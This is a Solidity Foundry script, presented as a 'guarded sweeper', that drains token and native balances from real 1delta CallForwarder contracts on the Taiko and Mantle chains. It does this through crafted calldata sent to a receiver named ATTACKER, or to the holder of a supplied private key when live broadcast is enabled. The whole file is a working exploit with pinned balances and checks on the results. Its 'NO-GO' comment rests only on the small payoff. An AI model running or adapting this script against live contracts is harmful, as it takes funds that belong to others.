// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function prank(address msgSender) external;
    function addr(uint256 privateKey) external returns (address);
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envString(string calldata name) external returns (string memory);
    function envUint(string calldata name) external returns (uint256);
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }

/// @notice Guarded sweeper for stranded balances on 1delta CallForwarders.
/// Dry-run: BROADCAST=0 (default) simulates as 0x...bEEF and asserts exact pinned balances/deltas.
/// Broadcast: BROADCAST=1 CONFIRM_BROADCAST=YES PRIVATE_KEY env + --broadcast flag.
/// NO-GO package: live net is ~$0.94, below the $5 execution floor; do not broadcast for profit.
contract Sweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant OLD_FWD = 0xfCa1154C643C32638AEe9a43eeE7f377f515c801;
    address constant NEW_FWD = 0xfCa11b85ac641f1ba215259566d579A45519e506;
    address constant ATTACKER = 0x000000000000000000000000000000000000bEEF;

    bytes32 constant OLD_CODEHASH = 0xfe64aeac99c67c4a5d15d96c532f93df0d20c39430c615dbb07dc672269294f4;
    bytes32 constant NEW_CODEHASH = 0x7cd800da1ec94661d428ac03b57f25e6f089083b50e7babe22b58a0e774d401e;

    address constant TAIKO_USDC = 0x07d83526730c7438048D55A4fc0b850e2aaB6f0b;
    address constant TAIKO_WETH = 0xA51894664A773981C6C112C43ce576f315d5b1B6;
    address constant TAIKO_MBTC = 0xf7fB2DF9280eB0a76427Dc3b34761DB8b1441a49;

    address constant MANTLE_USDT = 0x201EBa5CC46D216Ce6DC03F6a759e8E766e956aE;
    address constant MANTLE_WETH = 0xdEAddEaDdeadDEadDEADDEAddEADDEAddead1111;
    address constant MANTLE_CMETH = 0xE6829d9a7eE3040e1276Fa75293Bde931859e8fA;
    address constant MANTLE_SUSDE = 0x211Cc4DD073734dA055fbF44a2b4667d5E5fE5d2;

    uint256 constant EXP_MANTLE_MNT = 400000000000000000;
    uint256 constant EXP_MANTLE_USDT = 107075;

    event Sweeped(address indexed forwarder, address indexed asset, address indexed receiver, uint256 amount, uint256 gasUsed);

    function _op(address asset, address receiver) internal pure returns (bytes memory) {
        return abi.encodePacked(bytes1(0x40), bytes1(0x01), asset, receiver, bytes1(0x00), uint128(0));
    }
    function _call(address[] memory assets, address receiver) internal pure returns (bytes memory) {
        bytes memory payload;
        for (uint256 i; i < assets.length; ++i) payload = abi.encodePacked(payload, _op(assets[i], receiver));
        return abi.encodeWithSelector(bytes4(0x6a0c90ff), payload);
    }
    function _sweepErc20(address fwd, address[] memory assets, uint256[] memory expected, address receiver, bool doPrank) internal {
        require(keccak256(fwd.code) == OLD_CODEHASH || keccak256(fwd.code) == NEW_CODEHASH, "codehash changed");
        uint256[] memory before = new uint256[](assets.length);
        uint256[] memory recvBefore = new uint256[](assets.length);
        for (uint256 i; i < assets.length; ++i) {
            before[i] = IERC20(assets[i]).balanceOf(fwd);
            require(before[i] > 0 && before[i] == expected[i], "pinned balance changed - refresh preflight");
            recvBefore[i] = IERC20(assets[i]).balanceOf(receiver);
        }
        bytes memory cd = _call(assets, receiver);
        if (doPrank) vm.prank(receiver);
        uint256 g = gasleft();
        (bool ok,) = fwd.call(cd);
        require(ok, "sweep failed");
        uint256 used = g - gasleft();
        for (uint256 i; i < assets.length; ++i) {
            require(IERC20(assets[i]).balanceOf(fwd) == 0, "forwarder residual");
            require(IERC20(assets[i]).balanceOf(receiver) - recvBefore[i] == before[i], "receiver delta");
            emit Sweeped(fwd, assets[i], receiver, before[i], used);
        }
    }
    function _sweepMantleOld(address fwd, address receiver, bool doPrank) internal {
        require(keccak256(fwd.code) == OLD_CODEHASH, "old codehash changed");
        uint256 natBefore = fwd.balance;
        uint256 usdtBefore = IERC20(MANTLE_USDT).balanceOf(fwd);
        require(natBefore > 0 && natBefore == EXP_MANTLE_MNT, "MNT pinned balance changed");
        require(usdtBefore > 0 && usdtBefore == EXP_MANTLE_USDT, "USDT pinned balance changed");
        address[] memory assets = new address[](2);
        assets[0] = address(0); assets[1] = MANTLE_USDT;
        uint256 recvBefore = receiver.balance;
        bytes memory cd = _call(assets, receiver);
        if (doPrank) vm.prank(receiver);
        (bool ok,) = fwd.call(cd);
        require(ok, "old sweep failed");
        require(fwd.balance == 0, "native residual");
        require(receiver.balance - recvBefore == natBefore, "native delta");
        require(IERC20(MANTLE_USDT).balanceOf(fwd) == 0, "usdt residual");
        emit Sweeped(fwd, address(0), receiver, natBefore, 0);
        emit Sweeped(fwd, MANTLE_USDT, receiver, usdtBefore, 0);
    }

    function run() external {
        bool broadcastMode = vm.envOr("BROADCAST", uint256(0)) != 0;
        address receiver = ATTACKER;
        if (broadcastMode) {
            require(keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256(bytes("YES")), "CONFIRM_BROADCAST=YES required");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            require(pk != 0, "PRIVATE_KEY env required");
            receiver = vm.addr(pk);
            vm.startBroadcast(pk);
        }

        if (block.chainid == 167000) {
            address[] memory assets = new address[](3);
            assets[0] = TAIKO_USDC; assets[1] = TAIKO_WETH; assets[2] = TAIKO_MBTC;
            uint256[] memory exp = new uint256[](3);
            exp[0] = 173915; exp[1] = 42188298021007; exp[2] = 17724832930207;
            _sweepErc20(OLD_FWD, assets, exp, receiver, !broadcastMode);
        } else if (block.chainid == 5000) {
            _sweepMantleOld(OLD_FWD, receiver, !broadcastMode);
            address[] memory assets = new address[](3);
            assets[0] = MANTLE_WETH; assets[1] = MANTLE_CMETH; assets[2] = MANTLE_SUSDE;
            uint256[] memory exp = new uint256[](3);
            exp[0] = 11504752344717; exp[1] = 4529655789133; exp[2] = 1311851559205904;
            _sweepErc20(NEW_FWD, assets, exp, receiver, !broadcastMode);
        } else {
            revert("unsupported chain id");
        }
        if (broadcastMode) vm.stopBroadcast();
    }
}
